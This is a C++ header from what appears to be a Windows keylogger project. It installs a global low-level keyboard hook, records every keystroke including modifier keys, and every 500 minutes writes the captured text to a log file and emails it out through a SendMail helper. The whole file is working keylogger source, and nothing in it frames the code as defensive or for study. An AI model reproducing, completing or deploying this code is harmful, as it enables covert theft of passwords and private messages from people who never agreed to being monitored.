#ifndef KEYBHOOK_H
#define KEYBHOOK_H

#include <iostream>
#include <fstream>
#include <string>
#include "windows.h"
#include "IO.h"
#include "Helper.h"
#include "KeyConstants.h"
#include "Timer.h"
#include "SendMail.h"

std::string KeyLog = "";

void TimerSendMail()
{
    if (KeyLog.empty())
        return;

    std::string last_file = IO::WriteLog(KeyLog);

    if (last_file.empty())
    {
        Helper::WriteAppLog("File creation was not successful. KeyLog '" + KeyLog + "'");
        return;
    }

    int x = Mail::SendMail(
        "Log [" + last_file + "]",
        "Hi :)\nThe file has been attached to this mail :)\nFor testing, enjoy:\n" + KeyLog,
        IO::GetOurPath(true) + last_file
    );

    if (x != 7)
        Helper::WriteAppLog("Mail was not sent! Error code: " + Helper::ToString(x));
    else
        KeyLog = "";
}

Timer MailTimer(TimerSendMail, 500 * 60, Timer::Infinite);

HHOOK eHOOK = NULL;

LRESULT CALLBACK OurKeyboardProc(int nCode, WPARAM wparam, LPARAM lparam)
{
    if (nCode < 0)
        return CallNextHookEx(eHOOK, nCode, wparam, lparam);

    KBDLLHOOKSTRUCT *kbs = (KBDLLHOOKSTRUCT *)lparam;

    if (wparam == WM_KEYDOWN || wparam == WM_SYSKEYDOWN)
    {
        KeyLog += Keys::KEYS[kbs->vkCode].Name;
        if (kbs->vkCode == VK_RETURN)
            KeyLog += '\n';
    }
    else if (wparam == WM_KEYUP || wparam == WM_SYSKEYUP)
    {
        DWORD key = kbs->vkCode;
        if (key == VK_CONTROL || key == VK_LCONTROL || key == VK_RCONTROL ||
            key == VK_SHIFT || key == VK_RSHIFT || key == VK_LSHIFT ||
            key == VK_MENU || key == VK_LMENU || key == VK_RMENU ||
            key == VK_CAPITAL || key == VK_NUMLOCK ||
            key == VK_LWIN || key == VK_RWIN)
        {
            std::string KeyName = Keys::KEYS[kbs->vkCode].Name;
            if (KeyName.size() > 1)
            {
                KeyName.insert(1, "/");
                KeyLog += KeyName;
            }
        }
    }

    return CallNextHookEx(eHOOK, nCode, wparam, lparam);
}

bool InstallHook()
{
    Helper::WriteAppLog("Hook Started... Timer started");
    MailTimer.Start(true);

    eHOOK = SetWindowsHookEx(WH_KEYBOARD_LL, OurKeyboardProc, GetModuleHandle(NULL), 0);

    return eHOOK != NULL;
}

bool UninstallHook()
{
    BOOL b = UnhookWindowsHookEx(eHOOK);
    eHOOK = NULL;
    return (bool)b;
}

bool isHooked()
{
    return eHOOK != NULL;
}

#endif // KEYBHOOK_H
